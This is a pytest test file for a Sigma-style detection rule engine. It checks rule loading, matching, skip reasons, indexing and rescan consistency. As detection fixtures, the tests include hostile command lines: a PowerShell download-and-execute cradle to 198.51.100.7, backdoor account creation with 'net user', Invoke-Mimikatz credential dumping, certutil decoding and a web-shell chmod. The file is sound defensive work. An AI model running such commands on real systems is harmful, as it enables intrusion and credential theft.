"""Rules in the form SigmaHQ's have, read from a folder as SigmaHQ's are laid out (hardening Phase 3-2,
definition of done 5): for each rule an event it must find and events it must not, the reasons the
ones it cannot evaluate are skipped with, the tags and the fields a match rests on, and that an event
is matched against the rules that could fit it, not against all of them.

The rules are in ``tests/sigma_rules`` (written for these tests: none is copied from a rule set).
"""
from __future__ import annotations

import base64
from pathlib import Path

import pytest

from casestrata.core import normalize, rules

NORM = normalize.default()
FOLDER = Path(__file__).parent / "sigma_rules"
SET = rules.builtin(NORM, [FOLDER])
OURS = {r.uid: r for r in SET.rules if r.uid.startswith("7c1d1a10-")}
SYSMON = "Microsoft-Windows-Sysmon/Operational"
PS = "Microsoft-Windows-PowerShell/Operational"


def uid(number: int) -> str:
    return f"7c1d1a10-{number:04d}-4c5e-9d11-{number:012d}"


def ev(artifact="evtx", channel="Security", code=None, lane="other", host="ws01", attrs=None, **columns):
    return rules.view_of(artifact, channel, None if code is None else str(code), lane, columns, attrs or {}, host)


def proc(command, image="C:\\Windows\\System32\\cmd.exe", **attrs):
    return ev(channel=SYSMON, code=1, lane="process", event_type="process_start", process_path=image,
              command_line=command, attrs=attrs)


def encoded(text: str, lead: str = "") -> str:
    """A PowerShell command line whose script is ``lead + text`` as PowerShell encodes it."""
    return "powershell.exe -enc " + base64.b64encode((lead + text).encode("utf-16-le")).decode()


PWSH = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
CRADLE = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')"
# number -> (events the rule must find, events it must not)
CASES: dict[int, tuple[list, list]] = {
    1: ([proc("powershell.exe -enc SQBFAFgA", PWSH), proc("powershell.exe /enc SQBFAFgA", PWSH),
         proc("pwsh.exe \u2013EncodedCommand SQBFAFgA", "C:\\Program Files\\PowerShell\\7\\pwsh.exe")],
        [proc("powershell.exe -file enc.ps1", PWSH), proc("cmd.exe /c echo -enc x")]),
    2: ([proc(encoded(CRADLE), PWSH), proc(encoded(CRADLE, "a"), PWSH), proc(encoded(CRADLE, "ab"), PWSH)],
        [proc(encoded("Get-ChildItem C:\\Users"), PWSH), proc("powershell IEX (New-Object Net.WebClient)", PWSH)]),
    3: ([proc("certutil.exe -decode a.txt b.exe", "C:\\Windows\\System32\\certutil.exe"),
         proc("cu.exe /decode a.txt b.exe", "C:\\Temp\\cu.exe", original_file_name="CertUtil.exe")],
        [proc("certutil.exe -hashfile a.txt", "C:\\Windows\\System32\\certutil.exe"),
         proc("certutil.exe -decode a.bin b.exe", "C:\\Windows\\System32\\certutil.exe"),
         proc("other.exe -decode a.txt", "C:\\Temp\\other.exe")]),
    4: ([proc("cmd.exe /c whoami", parent_path="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE")],
        [proc("cmd.exe /c C:\\Program Files\\Vendor\\addin.cmd",
              parent_path="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"),
         proc("cmd.exe /c whoami", parent_path="C:\\Windows\\explorer.exe")]),
    5: ([proc("C:\\Windows\\System32\\rundll32.exe", "C:\\Windows\\System32\\rundll32.exe"),
         proc('"C:\\Windows\\System32\\rundll32.exe"', "C:\\Windows\\System32\\rundll32.exe")],
        [proc("rundll32.exe shell32.dll,Control_RunDLL", "C:\\Windows\\System32\\rundll32.exe")]),
    6: ([proc("net user backdoor P@ssw0rd /add"), proc("NET1.EXE  USER  svc x /ADD")],
        [proc("net user backdoor"), proc("net localgroup administrators backdoor /add")]),
    7: ([proc("powershell Invoke-Mimikatz -DumpCreds", PWSH)], [proc("powershell invoke-mimikatz -DumpCreds", PWSH)]),
    8: ([proc("cmd /c whoami & net group \"domain admins\""), proc("whoami && nltest /dclist: && net group x")],
        [proc("whoami /all"), proc("ipconfig /all")]),
    101: ([ev(code=4624, lane="auth", logon_type=10, src_ip="203.0.113.50")],
          [ev(code=4624, lane="auth", logon_type=10, src_ip="10.1.2.3"), ev(code=4624, lane="auth", logon_type=10),
           ev(code=4624, lane="auth", logon_type=3, src_ip="203.0.113.50"),
           ev(code=4625, lane="auth", logon_type=10, src_ip="203.0.113.50")]),
    102: ([ev(code=1102), ev(code=517)], [ev(code=1100), ev(channel="System", code=1102)]),
    103: ([ev(code=4648, lane="auth", src_port=50123, actor_account="corp\\alice")],
          [ev(code=4648, lane="auth", src_port=445, actor_account="corp\\alice"),
           ev(code=4648, lane="auth", src_port=50123), ev(code=4648, lane="auth", src_port=50123, actor_account="corp\\ws01$"),
           ev(code=4648, lane="auth", src_port="n/a", actor_account="corp\\alice")]),
    104: ([ev(code=4624, lane="auth", logon_type=3)],
          [ev(code=4624, lane="auth", logon_type=3, attrs={"workstation": "WS02"})]),
    201: ([ev(channel=SYSMON, code=11, lane="file", event_type="file_create",
              file_path="C:\\Users\\kim\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.lnk")],
          [ev(channel=SYSMON, code=11, lane="file", event_type="file_create", file_path="C:\\Users\\kim\\x.lnk"),
           ev(channel=SYSMON, code=23, lane="file", event_type="file_deleted",
              file_path="C:\\Users\\kim\\Start Menu\\Programs\\Startup\\x.lnk")]),
    202: ([ev(channel=SYSMON, code=13, lane="registry", event_type="registry_set",
              registry_key="HKU\\S-1-5-21\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd",
              attrs={"registry_value": "C:\\Users\\Public\\upd.exe"})],
          [ev(channel=SYSMON, code=13, lane="registry", event_type="registry_set",
              registry_key="HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd",
              attrs={"registry_value": "C:\\Program Files\\Vendor\\upd.exe"})]),
    203: ([ev(channel=SYSMON, code=3, lane="network", event_type="network_connect", dst_port=4444,
              dst_ip="198.51.100.7", attrs={"initiated": "true"})],
          [ev(channel=SYSMON, code=3, lane="network", event_type="network_connect", dst_port=4444,
              dst_ip="127.0.0.1", attrs={"initiated": "true"}),
           ev(channel=SYSMON, code=3, lane="network", event_type="network_connect", dst_port=443,
              dst_ip="198.51.100.7", attrs={"initiated": "true"}),
           ev(channel=SYSMON, code=3, lane="network", event_type="network_connect", dst_port=4444,
              dst_ip="198.51.100.7", attrs={"initiated": "false"})]),
    204: ([ev(channel=SYSMON, code=22, lane="network", event_type="dns_query", domain="cdn.update-check.top")],
          [ev(channel=SYSMON, code=22, lane="network", event_type="dns_query", domain="top.example.com")]),
    205: ([ev(channel=SYSMON, code=10, lane="process", event_type="process_access",
              attrs={"target_path": "C:\\Windows\\System32\\lsass.exe", "granted_access": "0x1010"})],
          [ev(channel=SYSMON, code=10, lane="process", event_type="process_access",
              attrs={"target_path": "C:\\Windows\\System32\\lsass.exe", "granted_access": "0x1000"}),
           ev(channel=SYSMON, code=8, lane="process", event_type="process_access",
              attrs={"target_path": "C:\\Windows\\System32\\lsass.exe", "granted_access": "0x1010"})]),
    207: ([ev(channel=PS, code=4104, lane="process",
              attrs={"script_block": "[System.Reflection.Assembly]::Load($b); $m::VirtualAlloc(0, 4096)"})],
          [ev(channel=PS, code=4104, lane="process", attrs={"script_block": "[System.Reflection.Assembly]::Load($b)"}),
           ev(channel=PS, code=4103, lane="process", attrs={"script_block": "System.Reflection VirtualAlloc"})]),
    301: ([ev("syslog", "auth.log", "ssh_failed", "auth", attrs={"message": "Failed password for invalid user admin from 203.0.113.9"}),
           ev("journald", "sshd", None, "auth", command_line="error: maximum authentication attempts exceeded for root")],
          [ev("syslog", "auth.log", "ssh_accepted", "auth", attrs={"message": "Accepted password for kim from 203.0.113.9"}),
           ev("evtx", "Security", 4625, "auth", attrs={"message": "Failed password for invalid user admin"})]),
    302: ([ev("auditd", "audit.log", "SYSCALL_EXECVE", "process", event_type="process_start",
              command_line="chmod 777 /var/www/html/shell.php")],
          [ev("auditd", "audit.log", "SYSCALL_EXECVE", "process", event_type="process_start", command_line="chmod 755 x"),
           ev("evtx", SYSMON, 1, "process", event_type="process_start", command_line="chmod 777 x")]),
    303: ([ev("cloudtrail", "us-east-1", "StopLogging", "system",
              attrs={"cloud_service": "cloudtrail.amazonaws.com", "cloud_action": "StopLogging"})],
          [ev("cloudtrail", "us-east-1", "StartLogging", "system",
              attrs={"cloud_service": "cloudtrail.amazonaws.com", "cloud_action": "StartLogging"}),
           ev("cloudtrail", "us-east-1", "StopLogging", "system",
              attrs={"cloud_service": "s3.amazonaws.com", "cloud_action": "StopLogging"})]),
    305: ([ev(channel="System", code=7045, attrs={"service_name": "PSEXESVC", "service_path": "%SystemRoot%\\PSEXESVC.exe"}),
           ev(channel="System", code=7045, attrs={"service_name": "upd", "service_path": "\\\\srv01\\admin$\\Temp\\x.exe"})],
          [ev(channel="System", code=7045, attrs={"service_name": "upd", "service_path": "C:\\Windows\\Temp\\x.exe"}),
           ev(channel="System", code=7045, attrs={"service_name": "VendorUpdater", "service_path": "\\\\s\\Temp\\v.exe"}),
           ev(channel="System", code=7036, attrs={"service_name": "PSEXESVC"})]),
}
SKIPPED = {9: "unsupported:aggregation", 206: "unmapped_field:PipeSecurityDescriptor", 304: "unmapped_logsource:qualys/scanner"}


def test_a_folder_laid_out_as_sigmahqs_is_read_with_the_folders_in_it():
    assert len(OURS) == len(CASES) + len(SKIPPED) >= 20
    assert {r.uid for r in OURS.values() if r.active} == {uid(n) for n in CASES}
    assert {r.uid: r.skip_reason for r in OURS.values() if not r.active} == {uid(n): why for n, why in SKIPPED.items()}
    assert [r for r in SET.rules if r.uid.startswith("cs-")] and all(r.active for r in SET.rules if r.uid.startswith("cs-"))
    assert str(FOLDER) in SET.source and "licenses of those folders" in SET.license
    assert SET.sha256 != rules.builtin(NORM).sha256


@pytest.mark.parametrize("number", sorted(CASES))
def test_a_rule_finds_what_it_describes_and_nothing_beside_it(number):
    rule = OURS[uid(number)]
    hits, misses = CASES[number]
    for view in hits:
        assert rule.matches(view), view
        assert uid(number) in SET.match(view)           # and through the index, as the worker asks
    for view in misses:
        assert not rule.matches(view), view
        assert uid(number) not in SET.match(view)


def test_an_event_is_matched_against_the_rules_that_could_fit_it():
    """With the rules of SigmaHQ there are thousands: each event is tried on those of its artifact
    and event code. What the index gives is what trying every rule gives."""
    views = [view for hits, misses in CASES.values() for view in hits + misses]
    fewer = 0
    for view in views:
        tried = SET.candidates(view)
        assert [r.uid for r in tried if r.matches(view)] == [r.uid for r in SET.active if r.matches(view)]
        fewer += len(tried) < len(SET.active)
    assert fewer == len(views)
    log_cleared = ev(code=1102)
    assert uid(102) in [r.uid for r in SET.candidates(log_cleared)]
    assert uid(101) not in [r.uid for r in SET.candidates(log_cleared)]      # needs 4624: not tried on a 1102
    assert uid(1) not in [r.uid for r in SET.candidates(log_cleared)]        # needs a process creation: another event type
    assert uid(305) not in [r.uid for r in SET.candidates(log_cleared)]      # the System channel, and 7045
    assert uid(303) not in [r.uid for r in SET.candidates(log_cleared)]      # and a CloudTrail rule another artifact
    assert uid(1) in [r.uid for r in SET.candidates(CASES[4][0][0])]         # every process creation rule, on one
    assert len(SET.candidates(ev("pcap", "", None, "network"))) < 3          # an artifact no rule here names


def test_the_codes_a_rule_needs_are_those_every_match_of_it_has():
    assert OURS[uid(102)].codes == {"1102", "517"} and OURS[uid(101)].codes == {"4624"}
    assert OURS[uid(205)].codes == {"10"} and OURS[uid(207)].codes == {"4104"}     # from the log source
    assert OURS[uid(305)].codes == {"7045"}    # the selection that stands alone at the top, whatever is beside it
    assert OURS[uid(1)].codes is None and OURS[uid(1)].artifacts == {"evtx", "mde"}
    assert OURS[uid(1)].types == {"process_start"} and OURS[uid(102)].channels == {"security"}
    assert OURS[uid(303)].artifacts == {"cloudtrail"}
    import yaml

    either = rules.compile_rule(yaml.safe_load(
        "{logsource: {product: windows, service: security}, "
        "detection: {a: {EventID: 4624}, b: {LogonType: 10}, condition: a or b}}"), NORM.sigma,
        frozenset(NORM.fields) | rules.CONTEXT, "t")
    assert either.active and either.codes is None      # an or at the top: a match may have neither code


def test_a_match_says_which_fields_it_rests_on_and_a_rule_keeps_its_tags():
    view = CASES[1][0][0]
    assert dict(SET.explain(view))[uid(1)] == ("command_line", "process_path")
    assert OURS[uid(1)].explain(CASES[1][1][0]) is None
    assert dict(SET.explain(CASES[4][0][0]))[uid(4)] == ("parent_path", "process_path")     # not the filter's field
    assert dict(SET.explain(CASES[301][0][0]))[uid(301)] == ("message",)                     # where the keyword was
    assert OURS[uid(1)].tags == ("attack.execution", "attack.t1059.001")
    assert OURS[uid(104)].tags == ()


def evtx(channel, code, data, provider="Microsoft-Windows-Sysmon"):
    return {"Event": {"System": {"Channel": channel, "EventID": str(code), "Computer": "WS01.corp.local",
                                 "Provider": {"Name": provider}, "TimeCreated": {"SystemTime": "2026-11-21T09:00:00.000000Z"},
                                 "EventRecordID": 7}, "EventData": data}}


def normalized(fields, artifact="evtx"):
    """The view the worker gives a rule: the standard fields, and the record as its parser read it."""
    n = NORM.apply(fields, artifact)
    return rules.view_of(n.artifact, n.channel, n.event_code, n.lane, n.columns, n.attrs, n.host, fields)


def test_the_rules_fit_events_as_the_normalizer_writes_them():
    """Not only views written by hand here: a Sysmon process creation and a 4624 through the mappings."""
    started = normalized(evtx(SYSMON, 1, {
        "Image": PWSH, "CommandLine": "powershell.exe /enc SQBFAFgA", "User": "CORP\\alice", "ProcessId": "4242",
        "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "ParentProcessId": "100"}))
    assert {uid(1), uid(4)} <= set(SET.match(started))
    logon = normalized(evtx("Security", 4624, {
        "TargetUserName": "alice", "TargetDomainName": "CORP", "LogonType": "10", "IpAddress": "203.0.113.50",
        "WorkstationName": "-"}, "Microsoft-Windows-Security-Auditing"))
    assert uid(101) in SET.match(logon)
    assert "cs-0004-rdp-logon" in SET.match(logon)          # the rule shipped with the project, beside it


@pytest.mark.parametrize(("spec", "view", "hit"), [
    ("{sel: {CommandLine|base64|contains: 'whoami'}, condition: sel}", proc("x " + base64.b64encode(b"whoami").decode()), True),
    ("{sel: {CommandLine|base64|contains: 'whoami'}, condition: sel}", proc("x " + base64.b64encode(b"WHOAMI").decode()), False),
    ("{sel: {CommandLine|wide|base64offset|contains: 'whoami'}, condition: sel}",
     proc(base64.b64encode("zz whoami zz".encode("utf-16-le")).decode()), True),
    ("{sel: {CommandLine|windash|contains: ' -k -p '}, condition: sel}", proc("svchost /k \u2014p x"), True),
    ("{sel: {CommandLine|windash|contains: ' -k '}, condition: sel}", proc("svchost k x"), False),
    ("{sel: {ProcessId|gt: 4000}, condition: sel}", proc("x", pid="4242"), True),
    ("{sel: {ProcessId|lte: 4000}, condition: sel}", proc("x", pid="4242"), False),
    ("{sel: {ProcessId|lte: 4000}, condition: sel}", proc("x"), False),               # no number there: no match
    ("{sel: {CommandLine|re: 'WHOAMI'}, condition: sel}", proc("whoami"), False),     # a pattern is cased unless it says i
    ("{sel: {CommandLine|re|i: 'WHOAMI'}, condition: sel}", proc("whoami"), True),
    ("{sel: {Computer: 'ws01'}, condition: sel}", proc("x"), True),
    ("{a: {CommandLine|contains: 'a'}, b: {CommandLine|contains: 'b'}, condition: all of them}", proc("ab"), True),
    ("{a: {CommandLine|contains: 'a'}, b: {CommandLine|contains: 'b'}, condition: all of them}", proc("a"), False),
    ("{a: {CommandLine|contains: 'a'}, _b: {CommandLine|contains: 'b'}, condition: 1 of them}", proc("b"), False),
    ("{sel: 'whoami', condition: sel}", proc("cmd /c WHOAMI"), True),                 # one keyword, without regard to case
])
def test_the_modifiers_and_conditions_of_sigma(spec, view, hit):
    import yaml

    rule = rules.compile_rule(yaml.safe_load("logsource: {product: windows, category: process_creation}\ndetection: " + spec),
                              NORM.sigma, frozenset(NORM.fields) | rules.CONTEXT, "t")
    assert rule.active, rule.skip_reason
    assert rule.matches(view) is hit


@pytest.mark.parametrize(("spec", "reason"), [
    ("{sel: {CommandLine|base64|utf16le: x}, condition: sel}", "unsupported:modifier_order:utf16"),     # text is encoded before base64
    ("{sel: {CommandLine|utf16le|contains: x}, condition: sel}", "unsupported:modifier_order:utf16"),    # and never left as bytes
    ("{sel: {CommandLine|contains|endswith: x}, condition: sel}", "unsupported:modifier_order"),
    ("{sel: {CommandLine|i: x}, condition: sel}", "unsupported:modifier_order"),
    ("{sel: {ProcessId|gt: many}, condition: sel}", "unsupported:bad_value"),
    ("{sel: {CommandLine|fieldref: Image}, condition: sel}", "unsupported:modifier:fieldref"),
])
def test_what_is_not_read_of_sigma_is_skipped_with_its_reason(spec, reason):
    import yaml

    rule = rules.compile_rule(yaml.safe_load("logsource: {product: windows, category: process_creation}\ndetection: " + spec),
                              NORM.sigma, frozenset(NORM.fields) | rules.CONTEXT, "t")
    assert (rule.active, rule.skip_reason) == (False, reason)


def test_a_folder_that_holds_what_is_no_rule_does_not_keep_the_rules_from_loading(tmp_path):
    (tmp_path / "deep" / "er").mkdir(parents=True)
    (tmp_path / "deep" / "er" / "ok.yml").write_text(
        "title: t\nid: one\nlogsource: {product: windows, service: security}\ndetection: {sel: {EventID: 1}, condition: sel}\n",
        encoding="utf-8")
    (tmp_path / "deep" / "broken.yml").write_bytes(b"title: [unclosed\n\x00")
    (tmp_path / "deep" / "list.yaml").write_text("- not\n- a rule\n", encoding="utf-8")
    (tmp_path / "again.yml").write_text(
        "title: u\nid: one\nlogsource: {product: windows, service: security}\ndetection: {sel: {EventID: 2}, condition: sel}\n",
        encoding="utf-8")
    made = rules.builtin(NORM, [tmp_path])
    mine = {r.uid: r for r in made.rules if not r.uid.startswith("cs-")}
    assert mine["one"].active and mine["one"].title == "u"                     # of two of one id the first by path is kept
    assert mine["deep/broken#0"].skip_reason == "unsupported:not_yaml"
    assert mine["deep/list#0"].skip_reason == "unsupported:not_a_rule"
    with pytest.raises(rules.RuleError):
        rules.builtin(NORM, [tmp_path / "nowhere"])


# --- a rule as SigmaHQ writes it, against a record as Windows writes it (the review of Phase 3) -------------
# These rules are written here in the form SigmaHQ's have. They ask for what the log says: "-" where
# there is no address, the user's name without its domain, upper and lower case as they were. The
# standard fields hold what the mappings made of that ("-" is no value, an account is domain\name in
# lower case), so a rule matched against the standard fields alone finds what it must not and misses
# what it must.

def compiled(detection: str, logsource: str = "{product: windows, service: security}"):
    import yaml

    rule = rules.compile_rule(yaml.safe_load(f"logsource: {logsource}\ndetection: {detection}"),
                              NORM.sigma, frozenset(NORM.fields) | rules.CONTEXT, "t")
    assert rule.active, rule.skip_reason
    return rule


def logon(code=4624, **data):
    base = {"TargetUserName": "alice", "TargetDomainName": "CORP", "LogonType": "3", "IpAddress": "10.0.0.11",
            "WorkstationName": "WS07", "AuthenticationPackageName": "NTLM"}
    return evtx("Security", code, {**base, **data}, "Microsoft-Windows-Security-Auditing")


AS_THE_LOG_SAYS = [
    # a filter for "no address": the event has none, the rule must not fire
    ("{sel: {EventID: 4624, LogonType: 10}, f: {IpAddress: '-'}, condition: sel and not f}",
     logon(LogonType="10", IpAddress="-"), False),
    ("{sel: {EventID: 4624, LogonType: 10}, f: {IpAddress: '-'}, condition: sel and not f}",
     logon(LogonType="10", IpAddress="203.0.113.9"), True),
    # a filter for the anonymous logon, by the name alone
    ("{sel: {EventID: 4624, LogonType: 3}, f: {TargetUserName: 'ANONYMOUS LOGON'}, condition: sel and not f}",
     logon(TargetUserName="ANONYMOUS LOGON", TargetDomainName="NT AUTHORITY"), False),
    # the user's name, which the standard field holds behind its domain
    ("{sel: {EventID: 4624, TargetUserName|startswith: 'Admin'}, condition: sel}", logon(TargetUserName="Administrator"), True),
    ("{sel: {EventID: 4624, TargetUserName: 'svc_backup'}, condition: sel}", logon(TargetUserName="svc_backup"), True),
    ("{sel: {EventID: 4624, TargetUserName: 'svc_backup'}, condition: sel}", logon(TargetUserName="svc_backup2"), False),
    ("{sel: {EventID: 4625, WorkstationName: '-'}, condition: sel}", logon(4625, WorkstationName="-"), True),
    ("{sel: {EventID: 4625, WorkstationName: '-'}, condition: sel}", logon(4625, WorkstationName="WS07"), False),
    # a pattern is cased, and the log's case is the case
    ("{sel: {EventID: 4624, TargetUserName|re: '^[A-Z0-9]{6,}\\$$'}, condition: sel}", logon(TargetUserName="DC01WS$"), True),
    ("{sel: {EventID: 4624, TargetUserName|re: '^[A-Z0-9]{6,}\\$$'}, condition: sel}", logon(TargetUserName="dc01ws$"), False),
    # a field the event does not have under that name is the standard field still (4688 has no Image)
    ("{sel: {EventID: 4688, Image|endswith: '\\\\whoami.exe'}, condition: sel}",
     evtx("Security", 4688, {"NewProcessName": "C:\\Windows\\System32\\whoami.exe", "SubjectUserName": "alice",
                             "SubjectDomainName": "CORP", "CommandLine": "whoami /all"},
          "Microsoft-Windows-Security-Auditing"), True),
]


@pytest.mark.parametrize(("detection", "fields", "hit"), AS_THE_LOG_SAYS)
def test_a_rule_written_for_what_the_log_says_is_matched_against_what_the_log_says(detection, fields, hit):
    assert compiled(detection).matches(normalized(fields)) is hit


def test_where_the_records_own_values_cannot_be_had_a_rule_for_no_value_still_means_no_value():
    """A record of a parser that cannot give its fields again (a CSV export) is matched on the
    standard fields alone. There "-" was made into no value: a rule that asks for "-" asks for that."""
    rule = compiled("{sel: {EventID: 4624, LogonType: 10}, f: {IpAddress: '-'}, condition: sel and not f}")
    n = NORM.apply(logon(LogonType="10", IpAddress="-"), "evtx")
    alone = rules.view_of(n.artifact, n.channel, n.event_code, n.lane, n.columns, n.attrs, n.host)   # no record beside it
    assert "src_ip" not in alone and rule.matches(alone) is False
    n = NORM.apply(logon(LogonType="10", IpAddress="203.0.113.9"), "evtx")
    assert rule.matches(rules.view_of(n.artifact, n.channel, n.event_code, n.lane, n.columns, n.attrs, n.host)) is True


def test_a_keyword_is_found_in_what_no_mapping_names():
    rule = compiled("{keywords: [mimikatz, 'HTool-'], condition: keywords}", "{product: windows, service: application}")
    hit = evtx("Application", 1000, {"param1": "C:\\Users\\bob\\mimikatz.exe", "param2": "0xc0000005"}, "Application Error")
    assert rule.matches(normalized(hit)) is True
    assert rule.explain(normalized(hit)) == ("param1",)
    assert rule.matches(normalized(evtx("Application", 1000, {"param1": "notepad.exe"}, "Application Error"))) is False
    nested = {"Event": {"System": hit["Event"]["System"], "EventData": {"Data": ["x", {"deep": ["HTool-Mimi"]}]}}}
    assert rule.matches(normalized(nested)) is True


def test_the_index_holds_a_code_as_the_rule_compares_it():
    """A rule compares an event code without regard to case; the index that picks the rules to try
    must not be stricter than the rule, or a rule that matches is never tried."""
    import yaml

    documents = [
        "title: a\nid: case-a\nlogsource: {product: linux, service: auth}\ndetection: {sel: {EventID: SSH_FAILED}, condition: sel}\n",
        "title: b\nid: case-b\nlogsource: {product: aws, service: cloudtrail}\ndetection: {sel: {EventID: stoplogging}, condition: sel}\n"]
    found = tuple(rules.compile_rule(yaml.safe_load(d), NORM.sigma, frozenset(NORM.fields) | rules.CONTEXT, "t") for d in documents)
    made = rules.Ruleset("t", "t", b"\x00" * 32, found)
    for rule, view in ((found[0], ev("syslog", "auth", "ssh_failed", "auth")),
                       (found[1], ev("cloudtrail", "cloudtrail.amazonaws.com", "StopLogging", "cloud"))):
        if rule.matches(view):                         # whatever the log source of the rule is here, the two agree
            assert rule.uid in made.match(view), rule.uid
    assert [r.uid for r in made.candidates(ev("cloudtrail", "", "StopLogging", "cloud"))] == [
        r.uid for r in made.candidates(ev("cloudtrail", "", "stoplogging", "cloud"))]
    assert found[0].codes == frozenset({"ssh_failed"}) and found[1].codes == frozenset({"stoplogging"})


def test_the_window_of_a_count_is_no_selection():
    import yaml

    rule = rules.compile_rule(yaml.safe_load(
        "logsource: {product: windows, service: security}\n"
        "detection: {selection: {EventID: 4625}, timeframe: 5m, condition: 1 of them}"),
        NORM.sigma, frozenset(NORM.fields) | rules.CONTEXT, "t")
    assert (rule.active, rule.skip_reason) == (False, "unsupported:timeframe")


RULE = ("title: {title}\n{id}logsource: {{product: windows, service: security}}\n"
        "detection: {{sel: {{EventID: {code}}}, condition: sel}}\n")


def test_two_rules_of_one_id_are_not_one_rule_dropped(tmp_path):
    """A rule a person changed and kept the id of: the first read is the rule, and the other is seen
    not to run. Also when the id is one of the rules shipped."""
    (tmp_path / "a.yml").write_text(RULE.format(title="first", id="id: one\n", code=4720), encoding="utf-8")
    (tmp_path / "b.yml").write_text(RULE.format(title="second", id="id: one\n", code=4726), encoding="utf-8")
    (tmp_path / "c.yml").write_text(RULE.format(title="mine", id="id: cs-0001-security-log-cleared\n", code=4719),
                                    encoding="utf-8")
    (tmp_path / "copy").mkdir()
    (tmp_path / "copy" / "a.yml").write_text(RULE.format(title="first", id="id: one\n", code=4720), encoding="utf-8")
    made = rules.builtin(NORM, [tmp_path, tmp_path])                 # and the folder named twice is read once
    mine = {r.uid: r for r in made.rules}
    assert mine["one"].active and mine["one"].title == "first"
    assert mine["one@b#0"].skip_reason == "duplicate_id:one" and mine["one@b#0"].title == "second"
    assert mine["cs-0001-security-log-cleared@c#0"].skip_reason == "duplicate_id:cs-0001-security-log-cleared"
    assert not any(uid.startswith("one@copy") or uid.startswith("one@a") for uid in mine)    # the same rule, twice
    assert len(made.rules) == len(rules.builtin(NORM).rules) + 3
    assert "one" in made.match(ev(code=4720)) and "one" not in made.match(ev(code=4726))


def test_a_rule_called_by_a_long_path_has_an_id_a_frame_takes(tmp_path):
    from casestrata.core import frames

    import yaml

    # a rule without an id is called by its path: one of 300 characters (Linux has such paths)
    document = yaml.safe_load(RULE.format(title="t", id="", code=4720))
    standard = frozenset(NORM.fields) | rules.CONTEXT
    by_path = rules.compile_rule(document, NORM.sigma, standard, "windows/builtin/" + "a" * 290 + "#0")
    other = rules.compile_rule(document, NORM.sigma, standard, "windows/builtin/" + "a" * 290 + "#1")
    assert by_path.active and len(by_path.uid) <= frames.REASON_MAX and by_path.uid != other.uid
    # and an id of 300 characters, read from a folder
    (tmp_path / "long.yml").write_text(RULE.format(title="u", id="id: " + "z" * 300 + "\n", code=4726), encoding="utf-8")
    made = rules.builtin(NORM, [tmp_path])
    (mine,) = [r for r in made.rules if not r.uid.startswith("cs-")]
    assert mine.active and len(mine.uid) <= frames.REASON_MAX
    assert mine.uid in made.match(ev(code=4726))
    # a record a rule of such an id matched is a record a frame takes
    from query_case import rec
    assert frames.encode(rec("1", rules=(mine.uid, by_path.uid)))
    with pytest.raises(frames.FrameError):
        frames.encode(rec("1", rules=("z" * 300,)))          # which is what an id as long as it was written is not


def test_a_folder_named_like_a_rule_file_and_a_file_that_cannot_be_read_do_not_stop_the_rules(tmp_path, monkeypatch):
    (tmp_path / "archive.yml").mkdir()                                          # a folder, whatever its name ends in
    (tmp_path / "archive.yml" / "inside.yml").write_text(RULE.format(title="in", id="id: inside\n", code=4720), encoding="utf-8")
    (tmp_path / "locked.yml").write_text(RULE.format(title="l", id="id: locked\n", code=4726), encoding="utf-8")
    real = Path.read_bytes

    def read(self):
        if self.name == "locked.yml":
            raise PermissionError(13, "denied")
        return real(self)
    monkeypatch.setattr(Path, "read_bytes", read)
    made = rules.builtin(NORM, [tmp_path])
    mine = {r.uid: r for r in made.rules if not r.uid.startswith("cs-")}
    assert mine["inside"].active and mine["locked#0"].skip_reason == "unsupported:unreadable"
    assert set(mine) == {"inside", "locked#0"}


def test_a_rescan_matches_a_stored_event_as_the_worker_matched_it_when_it_was_read(tmp_path):
    """The worker gives a rule the record as its parser read it; a rescan has the stored event, and
    has the record again from what the case kept of it. The two must find the same."""
    import json

    from casestrata.core import worker
    from casestrata.core.frames import Request
    from casestrata.core.ingest import detections
    from casestrata.core.parsers import RawRecord, registry
    from query_case import Case

    folder = tmp_path / "rules"
    folder.mkdir()
    for number, detection in enumerate([
            "{sel: {EventID: 4624, LogonType: 3}, f: {TargetUserName: 'ANONYMOUS LOGON'}, condition: sel and not f}",
            "{sel: {EventID: 4624, TargetUserName|startswith: 'Admin'}, condition: sel}",
            "{sel: {EventID: 4624, LogonType: 10}, f: {IpAddress: '-'}, condition: sel and not f}",
            "{keywords: ['kerberoast'], condition: keywords}"]):
        (folder / f"r{number}.yml").write_text(
            f"title: r{number}\nid: as-the-log-says-{number}\nlogsource: {{product: windows, service: security}}\n"
            f"detection: {detection}\n", encoding="utf-8")
    ruleset = rules.builtin(NORM, [folder])
    events = [logon(TargetUserName="ANONYMOUS LOGON", TargetDomainName="NT AUTHORITY"),     # r0 must not fire
              logon(TargetUserName="Administrator"),                                        # r0, r1
              logon(LogonType="10", IpAddress="-"),                                         # none: no address
              logon(LogonType="10", IpAddress="203.0.113.9", Note="a Kerberoast attempt")]  # r2, r3 (a value no mapping names)
    parser = registry.get("evtx")
    request = Request("evtx", "root:kape/Security.evtx", bytes(32), 0, None, origin="original", artifact="evtx",
                      norm_hash=NORM.norm_hash.hex(), rules_hash="")
    normalizing = worker._Normalizing(request, parser, NORM)
    normalizing.ruleset = ruleset
    records = [normalizing(RawRecord(f"rec:{n}", fields, json.dumps(fields).encode())) for n, fields in enumerate(events)]
    mine = [tuple(uid for uid in record.norm.rules if uid.startswith("as-the-log-says")) for record in records]
    assert mine == [(), ("as-the-log-says-0", "as-the-log-says-1"), (), ("as-the-log-says-2", "as-the-log-says-3")]

    case = Case(tmp_path)
    try:
        case.rule_ids = detections.ensure(case.conn, ruleset)
        case.stream(records, artifact="evtx", name="Security.evtx")

        def stored():
            return case.conn.execute(
                "SELECT e.record_ref, r.rule_uid, d.matched FROM detections d JOIN rules r ON r.rule_id = d.rule_id "
                "JOIN events e ON e.event_id = d.event_id WHERE r.rule_uid LIKE 'as-the-log-says%' "
                "ORDER BY e.record_ref, r.rule_uid").fetchall()
        at_ingest = stored()
        assert [(ref, uid) for ref, uid, _ in at_ingest] == [
            ("rec:1", "as-the-log-says-0"), ("rec:1", "as-the-log-says-1"),
